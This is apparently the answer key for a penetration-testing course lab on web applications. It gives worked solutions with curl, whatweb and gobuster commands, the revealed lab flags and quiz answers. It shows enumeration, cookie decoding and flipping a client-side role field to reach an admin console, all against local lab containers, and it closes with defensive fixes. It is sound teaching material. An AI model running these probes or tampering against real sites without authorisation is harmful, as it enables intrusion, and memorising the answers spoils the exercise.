# Answers: Introduction to Web Applications — worked solutions and quiz

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 05 · Level 200 (OSCP)

Worked solutions for every lab exercise, then a self-check quiz. Exact version digits and byte sizes
depend on the day you built the images, so match the **shape** of the output, not the exact numbers.
CLI commands run inside the attacker after `docker exec -it pen200-m05-kali bash`; browser/proxy steps
run on your host against the loopback URLs. The five flags are fixed lab constants and are revealed
here — try each exercise before reading on.

**Flag summary (for self-checking):**

| Skill | Flag | Where |
|-------|------|-------|
| Cookie decode (Ex. 3) | `FLAG-COOKIE-c73f08ab` | base64 `session` cookie |
| Content enum via robots.txt (Ex. 4) | `FLAG-ROBOTS-91d4e6c2` | `/secret-notes/` |
| Directory brute force (Ex. 4) | `FLAG-HIDDEN-2a6b8f30` | `/backup/` (unlinked) |
| Response-header read (Ex. 5) | `FLAG-HEADER-5e9a2d41` | `X-Debug-Token` on `/api/status.php` |
| Intercept + modify (Ex. 6) | `FLAG-ADMIN-7d1c54ef` | `POST /login.php` with `role=admin` |

---

## Exercise 1 — Read a raw HTTP request and response

From Kali, make a verbose request and read both halves of the exchange:

```bash
curl -v http://pen200-m05-webapp/ 2>&1 | head -n 25
```

```
> GET / HTTP/1.1                       <- request line: method GET, path /, HTTP/1.1
> Host: pen200-m05-webapp
> User-Agent: curl/8.x
> Accept: */*
>
< HTTP/1.1 200 OK                      <- status line: code 200
< Server: Apache/2.4.62 (Debian)
< X-Powered-By: PHP/8.2.26
< X-App-Version: AcmePortal/2.3.1
< Set-Cookie: session=dWlkPTEwMDE7cm9sZT11c2VyO3Rva2VuPUZMQUctQ09PS0lFLWM3M2YwOGFi; path=/
< Content-Type: text/html; charset=UTF-8
```

Headers only, the faster way:

```bash
curl -sI http://pen200-m05-webapp/
```

**What to record.** Method `GET`; status `200 OK`; `Server: Apache/2.4.x (Debian)`;
`X-Powered-By: PHP/8.2.x`; and the `Set-Cookie: session=...; path=/`. The cookie has **no**
`HttpOnly`, **no** `Secure`, **no** `SameSite` — three missing protective attributes, each a finding
(JavaScript can read it, it can ride over plain HTTP, and it is sent on cross-site requests).

**Reasoning.** Everything later in the module is built on reading this exchange. Note the cookie's
value *looks* opaque but is just base64 — Exercise 3 exploits that.

---

## Exercise 2 — Fingerprint the stack of both apps

**Portal** — header-driven, so `curl`/`whatweb` tell you everything:

```bash
whatweb http://pen200-m05-webapp/
```

```
http://pen200-m05-webapp/ [200 OK] Apache[2.4.62], PHP[8.2.26],
  HTTPServer[Debian Linux][Apache/2.4.62 (Debian)], Cookies[session],
  MetaGenerator[AcmePortal 2.3.1], HTTPServer, X-Powered-By[PHP/8.2.26]
```

Evidence: **web server** = Apache (from `Server`), **language** = PHP (from `X-Powered-By` and the
`session` cookie / `.php` extensions), **version/build** = `AcmePortal 2.3.1` (from the
`<meta name="generator">` tag, the `X-App-Version` header and the footer). 

**Juice Shop** — a single-page app; the stack is in the JS and a few headers:

```bash
whatweb -a 3 http://pen200-m05-juice:3000/
```

```
http://pen200-m05-juice:3000/ [200 OK] X-Powered-By[Express], HTML5, Script,
  JavaScript, Title[OWASP Juice Shop], Email, ...
```

Evidence: **server/framework** = Node.js + **Express** (from `X-Powered-By: Express`); the client is
an **Angular** SPA — visible in the browser via the Wappalyzer extension and the `main-es*.js` bundle
names in the Network tab; **title/app** = OWASP Juice Shop. Confirm in a browser at
`http://127.0.0.1:3000/` with dev tools / Wappalyzer, since header evidence alone understates an SPA.

**The header that would disappear under `ServerTokens Prod`:** the `Server` header's detail collapses
from `Apache/2.4.62 (Debian)` to just `Apache` (version and OS suppressed). (`X-Powered-By` is removed
separately with `expose_php = Off`.) Record that the portal leaks version info on purpose.

---

## Exercise 3 — Developer tools and decoding the session cookie

Browse `http://127.0.0.1:8081/` through the browser. Open dev tools (F12):

- **Network** tab → reload → click the `/` request → see the same headers as Exercise 1.
- **Application** (Chrome) / **Storage** (Firefox) → Cookies → `127.0.0.1` → the `session` cookie.
  Its value is base64; note again there is no `HttpOnly`.
- **View source** shows the hints: `<meta generator>`, `<!-- health check endpoint: /api/status.php -->`
  (used in Ex. 5) and the hidden `role` field (used in Ex. 6).

Decode the cookie. Copy its value and base64-decode it (from Kali or any shell):

```bash
echo 'dWlkPTEwMDE7cm9sZT11c2VyO3Rva2VuPUZMQUctQ09PS0lFLWM3M2YwOGFi' | base64 -d
# uid=1001;role=user;token=FLAG-COOKIE-c73f08ab
```

**Cookie flag:** `FLAG-COOKIE-c73f08ab`.

**Reasoning.** The value decodes to readable `key=value` state — including `role=user`. The app stored
**application state on the client**. That is the weakness: a client can read it (no `HttpOnly`) and,
worse, change it. The secure pattern is an opaque random session ID whose state lives server-side.
Exercise 6 turns the `role` observation into an actual access-control break.

**Dead end worth knowing.** The base64 string is not encryption — do not waste time "cracking" it.
`base64 -d` (or Burp's Decoder / dev-tools console `atob()`) reads it instantly.

---

## Exercise 4 — Content and directory enumeration

First the free disclosure — read `robots.txt` by hand:

```bash
curl -s http://pen200-m05-webapp/robots.txt
# User-agent: *
# Disallow: /secret-notes/
# Disallow: /cgi-bin/
```

`Disallow` is a signpost, not a control. Fetch the disclosed path:

```bash
curl -s http://pen200-m05-webapp/secret-notes/
# Internal migration notes - do not share externally.
# Legacy portal retires end of quarter. Backups under /backup (temp).
# FLAG-ROBOTS-91d4e6c2
```

**Robots flag:** `FLAG-ROBOTS-91d4e6c2`. Note it also *hints* at `/backup` — but you should find that
independently by brute forcing, because real targets rarely hand you the next path.

Now brute-force the unlinked surface (any one of the three tools; `gobuster` shown):

```bash
gobuster dir -u http://pen200-m05-webapp/ \
  -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak -t 30
```

```
/index.php            (Status: 200) [Size: 1120]
/login.php            (Status: 200) [Size: 540]
/robots.txt           (Status: 200) [Size: 55]
/backup               (Status: 301) [Size: 320]   <- unlinked, NOT in robots.txt
/server-status        (Status: 403) [Size: 275]   <- present but forbidden
```

Equivalent with ffuf or feroxbuster:

```bash
ffuf -u http://pen200-m05-webapp/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403
feroxbuster -u http://pen200-m05-webapp/ -w /usr/share/wordlists/dirb/common.txt
```

Fetch the discovered directory:

```bash
curl -s http://pen200-m05-webapp/backup/
# ... db_dump_2024.sql.bak / users_export.csv / FLAG-HIDDEN-2a6b8f30
```

**Hidden flag:** `FLAG-HIDDEN-2a6b8f30`.

**Reasoning.** `/backup` returns `301` (a redirect to `/backup/`) — a directory you were never shown
and that `robots.txt` did not list. `/server-status` returns `403`: present but access-controlled —
still worth recording, because "forbidden" confirms the resource exists and may be reachable by other
means. A wall of `404`s is noise; `200`/`301`/`403` are signal.

**Dead end worth knowing.** Against an SPA like Juice Shop, this same brute force returns `200` for
almost every path (the server hands back `index.html` for unknown routes). There you filter by
response **size** (`ffuf -fs <len>`) or read the app's JavaScript for routes, rather than trusting
status codes.

---

## Exercise 5 — Find a flag in a response header

The home page source (Ex. 3) contained: `<!-- health check endpoint: /api/status.php -->`. That
endpoint returns JSON with nothing interesting in the body — the secret is in a **response header**:

```bash
curl -sI http://pen200-m05-webapp/api/status.php
```

```
HTTP/1.1 200 OK
Content-Type: application/json
X-Debug-Token: FLAG-HEADER-5e9a2d41
```

**Header flag:** `FLAG-HEADER-5e9a2d41`.

In the browser you would find the same by opening dev tools → Network → request `/api/status.php` →
**Response Headers** → `X-Debug-Token`.

**Reasoning.** This is the headers lesson's point: data lives in headers as often as in bodies. A
body-only look (`curl -s .../api/status.php` prints just `{"status":"ok","build":"2.3.1"}`) misses it
entirely — you must read headers (`-I`, or the Network tab). The endpoint was discoverable from a
source comment, reinforcing "read the HTML, not just the rendered page."

---

## Exercise 6 — Intercept and modify a request (capstone)

Configure the browser to proxy through Burp/ZAP on `127.0.0.1:8080`, browse to
`http://127.0.0.1:8081/`, and turn **Intercept on** (Burp: Proxy → Intercept; ZAP: set a break point).

Submit the login form (any username/password). The request pauses in the proxy:

```
POST /login.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Cookie: session=dWlkPTEwMDE7cm9sZT11c2VyO3Rva2VuPUZMQUct...
Content-Length: 41

username=admin&password=whatever&role=user
```

**The modification:** change `role=user` to `role=admin` in the body, then **forward** the request.
(You can also do this in Burp **Repeater** / ZAP **Requester** without re-driving the browser.) The
response is now the privileged page:

```
HTTP/1.1 200 OK
...
<h1>Administrator console</h1>
<p>Welcome, administrator. Privileged area unlocked.</p>
<p>FLAG-ADMIN-7d1c54ef</p>
```

**Admin flag:** `FLAG-ADMIN-7d1c54ef`.

The CLI equivalent (proves the same point without a GUI):

```bash
curl -s -d 'username=admin&password=x&role=admin' http://pen200-m05-webapp/login.php | grep FLAG
# FLAG-ADMIN-7d1c54ef
# the default request (role=user) returns HTTP 401:
curl -s -o /dev/null -w '%{http_code}\n' -d 'username=admin&password=x&role=user' \
     http://pen200-m05-webapp/login.php     # 401
```

**Reasoning.** The server decided authorisation from a **client-supplied** `role` field (body or
cookie). Because the client controls it, flipping it to `admin` grants the admin view — classic broken
access control, and the natural next step from the Exercise 3 observation that state lived client-side.
The intercepting proxy is what makes this trivial: you edit the request *after* the browser builds it
and *before* the server sees it.

**The finished web map should contain**, for the portal:

| Facet | Value |
|-------|-------|
| Routes/methods | `GET /`, `POST /login.php`, `GET /secret-notes/`, `GET /backup/`, `GET /api/status.php` |
| Technologies | Apache 2.4.x (Debian), PHP 8.2.x, "AcmePortal 2.3.1" |
| Cookie | `session` (base64 client-side state; **no** HttpOnly/Secure/SameSite) |
| Trust boundary broken | authorisation from client-supplied `role` |
| Flags | COOKIE, ROBOTS, HIDDEN, HEADER, ADMIN (all five) |

Top fixes a defender should make: (1) never trust a client `role` — enforce authorisation
server-side; (2) harden the `session` cookie (HttpOnly/Secure/SameSite) and use an opaque server-side
session ID; (3) strip `Server`/`X-Powered-By`/`X-App-Version`/debug headers; (4) remove the `/backup`
directory and the `robots.txt` disclosure.

---

## Self-check quiz

1. **What are the three parts of an HTTP/1.1 request, in order?**
2. **Which status-code class means "client error", and what do `401`, `403` and `404` each tell an
   enumerator?**
3. **Why does an intercepting proxy let you read HTTPS traffic in cleartext, and what one-time setup
   makes that work?**
4. **Name the three security-relevant `Set-Cookie` attributes this lab's portal is missing, and what
   each one would protect against.**
5. **During directory brute forcing against a single-page app, status-code filtering stops working.
   Why, and what do you filter on instead?**
6. **What is the difference between a session cookie that holds an opaque ID and one that holds
   `role=user` (even base64-encoded), from an attacker's point of view?**
7. **`robots.txt` lists `Disallow: /secret-notes/`. Is that an access control? What is it useful for
   to an attacker?**
8. **Which `curl` flag shows response headers without the body, and why did Exercise 5 require it?**
9. **In Exercise 6, exactly what did the server trust that it should not have, and what is the correct
   place to make that decision?**
10. **Name two ways a defender would detect the content-discovery brute force you ran in Exercise 4.**

### Answers

1. The **request line** (method, path, HTTP version), the **headers** (one `Name: value` per line),
   and — after a blank line — an optional **body**.
2. The **`4xx`** class. `401` = authentication required/failed; `403` = authenticated-or-not, the
   resource exists but access is forbidden (so it *exists* — a lead); `404` = not found/absent.
3. The proxy terminates TLS at your own machine — it decrypts, shows you cleartext, then re-encrypts to
   the server — so you read the real request/response. The one-time setup is **installing the proxy's
   CA certificate** in the browser so it trusts the proxy's on-the-fly certificates.
4. **`HttpOnly`** (blocks JavaScript from reading the cookie — mitigates theft via XSS), **`Secure`**
   (cookie only sent over HTTPS — stops cleartext leakage), **`SameSite`** (controls cross-site
   sending — front-line CSRF defence).
5. An SPA serves its `index.html` (`200`) for essentially every path, so every guess looks like a hit.
   Filter on **response size/length** instead (e.g. `ffuf -fs`), or read the app's JavaScript bundles
   for the real routes.
6. An opaque ID is meaningless to the attacker and useless to tamper with — the real state is
   server-side. A cookie holding `role=user` puts **state the attacker can read and change** on the
   client; base64 is encoding, not protection, so the attacker simply flips the value.
7. No — it is not an access control; it only asks crawlers not to index paths. To an attacker it is a
   **free, developer-written list of paths they wanted hidden** — i.e. good places to look.
8. **`-I`** (`curl -I`, a HEAD-style headers-only request; `-i` includes headers *with* the body).
   Exercise 5's flag was in the `X-Debug-Token` **response header**, not the body, so a body-only fetch
   missed it.
9. It trusted a **client-supplied `role` value** (POST field / cookie) to decide authorisation.
   Authorisation must be decided **server-side**, from the authenticated session — never from data the
   client can set.
10. Any two of: a **404 storm** (many requests to non-existent paths from one source in a short window)
    in access logs; a scanner **`User-Agent`** (`gobuster`/`feroxbuster`/`ffuf`); a **WAF/rate-limiter**
    signature; sequential wordlist ordering; requests to canary/sensitive paths (`/.git`, `/.env`).
